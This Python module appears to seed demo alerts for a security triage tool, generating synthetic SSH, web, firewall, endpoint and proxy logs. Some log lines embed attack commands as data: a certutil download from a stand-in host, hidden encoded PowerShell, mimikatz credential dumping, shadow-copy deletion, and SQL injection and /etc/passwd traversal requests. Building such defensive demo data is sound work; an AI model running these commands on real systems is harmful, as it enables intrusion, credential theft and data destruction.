"""
Demo data: realistic alerts + the bundled runbooks, so a new user sees a working product.

The scenarios use RFC 5737 documentation IPs (203.0.113.x, 198.51.100.x) and reserved
.example/.test domains so no real third party is ever named as an attacker.
"""
from __future__ import annotations

import random
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import AsyncSession

from app.models.alert import Alert
from app.models.document import Document
from app.models.system import System
from app.services import rag
from app.services.agent import investigate_alert
from app.services.llm import RuleBasedClient

RUNBOOK_DIR = Path(__file__).resolve().parent.parent / "runbooks"


def _syslog(ts: datetime, host: str, msg: str) -> str:
    return f"{ts:%b %d %H:%M:%S} {host} sshd[{random.randint(1000, 9999)}]: {msg}"


def ssh_bruteforce_success(ts: datetime, ip="203.0.113.45") -> str:
    out, t = [], ts
    for i in range(14):
        user = "root" if i % 4 == 0 else "admin"
        out.append(_syslog(t, "bastion-01", f"Failed password for {'invalid user ' if user != 'root' else ''}{user} from {ip} port {40000 + i} ssh2"))
        t += timedelta(seconds=3)
    out.append(_syslog(t, "bastion-01", f"Accepted password for admin from {ip} port 40020 ssh2"))
    return "\n".join(out)


def ssh_spray(ts: datetime, ip="198.51.100.23") -> str:
    users = ["admin", "test", "oracle", "ubuntu", "postgres", "git", "deploy", "backup"]
    return "\n".join(
        _syslog(ts + timedelta(seconds=2 * i), "bastion-01", f"Failed password for invalid user {users[i % len(users)]} from {ip} port {50000 + i} ssh2")
        for i in range(18))


def ssh_typo(ts: datetime, ip="10.0.4.22") -> str:
    out = [_syslog(ts + timedelta(seconds=5 * i), "bastion-01", f"Failed password for maria from {ip} port {52000 + i} ssh2") for i in range(3)]
    out.append(_syslog(ts + timedelta(seconds=20), "bastion-01", f"Accepted password for maria from {ip} port 52010 ssh2"))
    return "\n".join(out)


def web_sqli(ts: datetime, ip="203.0.113.77") -> str:
    def line(t, path, status, size, ua="sqlmap/1.7.2#stable (https://sqlmap.org)"):
        return f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S +0000}] "GET {path} HTTP/1.1" {status} {size} "-" "{ua}"'
    paths = [("/products?id=1%27", 500, 312), ("/products?id=1'--", 200, 1840), ("/products?id=1 UNION SELECT username,password FROM users--", 200, 48210),
             ("/products?id=1+or+1=1", 200, 5230), ("/download?file=../../../../etc/passwd", 200, 1722)]
    return "\n".join(line(ts + timedelta(seconds=i), p, s, z) for i, (p, s, z) in enumerate(paths))


def web_dirscan(ts: datetime, ip="198.51.100.23") -> str:
    ua = "Mozilla/5.00 (Nikto/2.1.6)"
    out = []
    for i in range(40):
        out.append(f'{ip} - - [{ts + timedelta(seconds=i):%d/%b/%Y:%H:%M:%S +0000}] "GET /{random.choice(["admin","backup","old","test","config","db","private"])}{i}.php HTTP/1.1" 404 196 "-" "{ua}"')
    return "\n".join(out)


def web_normal(ts: datetime, ip="198.51.100.200") -> str:
    paths = ["/", "/pricing", "/docs", "/api/status", "/login", "/dashboard"]
    return "\n".join(
        f'{ip} - - [{ts + timedelta(seconds=i):%d/%b/%Y:%H:%M:%S +0000}] "GET {paths[i % len(paths)]} HTTP/1.1" 200 {random.randint(900, 9000)} "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"'
        for i in range(30))


def endpoint_intrusion(ts: datetime) -> str:
    t = lambda s: (ts + timedelta(seconds=s)).strftime("%Y-%m-%dT%H:%M:%SZ")
    return "\n".join([
        f'{t(0)} host=WS-FIN-14 user=jdoe process=powershell.exe cmdline="powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="',
        f'{t(4)} host=WS-FIN-14 user=jdoe process=certutil.exe cmdline="certutil -urlcache -f http://evil-updates.example/payload.bin C:\\Users\\Public\\p.bin"',
        f'{t(9)} host=WS-FIN-14 user=jdoe action=allow src=10.0.7.14 dst=203.0.113.99 dport=443 proto=tcp bytes=48211',
        f'{t(31)} host=WS-FIN-14 user=SYSTEM process=rundll32.exe cmdline="rundll32.exe C:\\Users\\Public\\p.bin,Start sekurlsa::logonpasswords mimikatz"',
    ])


def ransomware_precursor(ts: datetime) -> str:
    t = lambda s: (ts + timedelta(seconds=s)).strftime("%Y-%m-%dT%H:%M:%SZ")
    return "\n".join([
        f'{t(0)} host=FS-01 user=svc-backup process=cmd.exe cmdline="cmd.exe /c vssadmin delete shadows /all /quiet"',
        f'{t(2)} host=FS-01 user=svc-backup process=bcdedit.exe cmdline="bcdedit /set {{default}} recoveryenabled no"',
    ])


def firewall_portscan(ts: datetime, ip="198.51.100.23") -> str:
    return "\n".join(
        f"{(ts + timedelta(seconds=i)):%Y-%m-%dT%H:%M:%SZ} fw=edge-fw action=deny src={ip} dst=192.0.2.10 dport={p} proto=tcp"
        for i, p in enumerate([21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 8080]))


def phishing_proxy(ts: datetime) -> str:
    return (f'{ts:%Y-%m-%dT%H:%M:%SZ} proxy=squid user=asmith action=allow src=10.0.3.51 method=GET '
            f'url="http://paypa1-secure.test/login?session=8812" category=uncategorized')


def eicar_edr(ts: datetime) -> str:
    return (f'{ts:%Y-%m-%dT%H:%M:%SZ} host=WS-HR-03 user=lchen process=chrome.exe file="eicar.com" '
            f'sha256=275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f action=quarantined')


def single_failure(ts: datetime) -> str:
    return _syslog(ts, "bastion-01", "Failed password for deploy from 10.0.4.9 port 53311 ssh2")


# (days_ago, hour, system_key, title, rule, reported_severity, source_ip, generator)
SCENARIOS = [
    (0, 9, "ssh", "Multiple failed SSH logins followed by success", "ssh-auth-anomaly", "high", "203.0.113.45", ssh_bruteforce_success),
    (1, 14, "ssh", "SSH password spraying detected", "ssh-many-users", "medium", "198.51.100.23", ssh_spray),
    (1, 16, "web", "Suspicious SQL keywords in web request", "waf-sqli", "high", "203.0.113.77", web_sqli),
    (2, 3, "fw", "Port scan from external host", "fw-portscan", "medium", "198.51.100.23", firewall_portscan),
    (2, 11, "ssh", "Failed logins for user maria", "ssh-auth-anomaly", "medium", "10.0.4.22", ssh_typo),
    (3, 8, "endpoint", "Encoded PowerShell execution on workstation", "edr-suspicious-ps", "high", "10.0.7.14", endpoint_intrusion),
    (4, 2, "endpoint", "Backup shadow copies deleted on file server", "edr-vss-delete", "critical", None, ransomware_precursor),
    (5, 13, "web", "High request rate from single IP", "web-rate-limit", "medium", "198.51.100.200", web_normal),
    (6, 10, "web", "Scanner user-agent detected", "web-scanner-ua", "medium", "198.51.100.23", web_dirscan),
    (7, 15, "endpoint", "Malware signature match (quarantined)", "av-detection", "low", None, eicar_edr),
    (8, 9, "proxy", "User visited uncategorised domain", "proxy-newdomain", "low", "10.0.3.51", phishing_proxy),
    (9, 20, "ssh", "SSH login failure", "ssh-auth-anomaly", "low", "10.0.4.9", single_failure),
    (11, 1, "ssh", "SSH password spraying detected", "ssh-many-users", "medium", "198.51.100.23", ssh_spray),
    (12, 17, "web", "Suspicious SQL keywords in web request", "waf-sqli", "high", "203.0.113.77", web_sqli),
]
SYSTEMS = {"ssh": ("Bastion SSH gateway", "linux-server"), "web": ("Production web app", "web-server"),
           "endpoint": ("Endpoint fleet (EDR)", "endpoint"), "fw": ("Edge firewall", "firewall"),
           "proxy": ("Corporate web proxy", "proxy")}


async def load_runbooks(db: AsyncSession, owner_id: uuid.UUID) -> int:
    existing = set((await db.execute(select(Document.filename).where(Document.owner_id == owner_id))).scalars().all())
    n = 0
    for path in sorted(RUNBOOK_DIR.glob("*.md")):
        if path.name not in existing:
            await rag.ingest_document(db, owner_id, path.name, path.read_bytes())
            n += 1
    return n


async def seed_demo(db: AsyncSession, owner_id: uuid.UUID, investigate: bool = True) -> dict[str, int]:
    random.seed(7)
    runbooks = await load_runbooks(db, owner_id)
    # Don't duplicate if the demo was already loaded.
    already = (await db.execute(select(func.count()).select_from(System).where(System.owner_id == owner_id, System.name == SYSTEMS["ssh"][0]))).scalar_one()
    if already:
        return {"runbooks": runbooks, "systems": 0, "alerts": 0}

    systems: dict[str, System] = {}
    for key, (name, typ) in SYSTEMS.items():
        s = System(owner_id=owner_id, name=name, system_type=typ)
        db.add(s)
        systems[key] = s
    await db.flush()

    now = datetime.now(timezone.utc)
    alerts: list[Alert] = []
    for days_ago, hour, key, title, rule, sev, ip, gen in SCENARIOS:
        ts = (now - timedelta(days=days_ago)).replace(hour=hour, minute=random.randint(0, 59), second=0, microsecond=0)
        if ts > now:
            ts -= timedelta(days=1)
        a = Alert(system_id=systems[key].id, title=title, rule=rule, reported_severity=sev, source_ip=ip,
                  raw_logs=gen(ts), occurred_at=ts, created_at=ts + timedelta(seconds=30))
        db.add(a)
        alerts.append(a)
    await db.commit()

    if investigate:
        llm = RuleBasedClient()  # instant + free; users can re-run any alert with the real LLM
        for a in sorted(alerts, key=lambda x: x.created_at)[:-2]:  # leave the 2 newest un-investigated for the demo
            await investigate_alert(db, a, owner_id, llm=llm)
    return {"runbooks": runbooks, "systems": len(systems), "alerts": len(alerts)}
